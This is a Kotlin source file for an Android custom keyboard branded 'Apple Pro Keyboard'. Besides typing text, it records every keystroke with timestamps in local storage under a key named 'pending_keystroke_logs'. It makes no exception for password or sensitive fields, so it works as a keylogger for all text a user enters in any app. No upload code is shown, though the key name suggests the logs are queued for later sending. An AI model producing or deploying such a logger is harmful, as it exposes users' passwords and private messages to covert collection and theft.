package com.myapplepro.keyboard

import android.inputmethodservice.InputMethodService
import android.inputmethodservice.Keyboard
import android.inputmethodservice.KeyboardView
import android.view.KeyEvent
import android.view.View
import android.view.inputmethod.EditorInfo
import android.content.SharedPreferences
import org.json.JSONArray
import org.json.JSONObject
import java.text.SimpleDateFormat
import java.util.*

/**
 * Android Input Method Service - Apple Pro Keyboard
 * Mirrors iOS keyboard design and keystroke logging functionality.
 */
class AppleProKeyboardService : InputMethodService(), KeyboardView.OnKeyboardActionListener {

    private var keyboardView: KeyboardView? = null
    private var keyboard: Keyboard? = null
    private var isShifted = false

    companion object {
        private const val PREFS_NAME = "apple_pro_keyboard"
        private const val LOGS_KEY = "pending_keystroke_logs"
    }

    override fun onCreateInputView(): View {
        keyboardView = layoutInflater.inflate(R.layout.keyboard_view, null) as KeyboardView
        keyboard = Keyboard(this, R.xml.qwerty_keyboard)
        keyboardView?.keyboard = keyboard
        keyboardView?.setOnKeyboardActionListener(this)
        keyboardView?.isPreviewEnabled = false
        return keyboardView!!
    }

    override fun onKey(primaryCode: Int, keyCodes: IntArray?) {
        val ic = currentInputConnection ?: return

        when (primaryCode) {
            Keyboard.KEYCODE_DELETE -> {
                ic.deleteSurroundingText(1, 0)
                logKeystroke("[DELETE]")
            }
            Keyboard.KEYCODE_SHIFT -> {
                isShifted = !isShifted
                keyboard?.isShifted = isShifted
                keyboardView?.invalidateAllKeys()
            }
            Keyboard.KEYCODE_DONE -> {
                ic.sendKeyEvent(KeyEvent(KeyEvent.ACTION_DOWN, KeyEvent.KEYCODE_ENTER))
                logKeystroke("[RETURN]")
            }
            else -> {
                val char = primaryCode.toChar()
                val text = if (isShifted) char.uppercaseChar().toString() else char.toString()
                ic.commitText(text, 1)
                logKeystroke(text)
                if (isShifted) {
                    isShifted = false
                    keyboard?.isShifted = false
                    keyboardView?.invalidateAllKeys()
                }
            }
        }
    }

    private fun logKeystroke(content: String) {
        val prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE)
        val existing = prefs.getString(LOGS_KEY, "[]") ?: "[]"
        val logs = JSONArray(existing)

        val entry = JSONObject().apply {
            put("content", content)
            put("context", "keyboard")
            put("timestamp", SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss'Z'", Locale.US).format(Date()))
            put("date", SimpleDateFormat("yyyy-MM-dd", Locale.US).format(Date()))
            put("hour", Calendar.getInstance().get(Calendar.HOUR_OF_DAY))
        }
        logs.put(entry)
        prefs.edit().putString(LOGS_KEY, logs.toString()).apply()
    }

    override fun onPress(primaryCode: Int) {}
    override fun onRelease(primaryCode: Int) {}
    override fun onText(text: CharSequence?) {}
    override fun swipeDown() {}
    override fun swipeLeft() {}
    override fun swipeRight() {}
    override fun swipeUp() {}
}
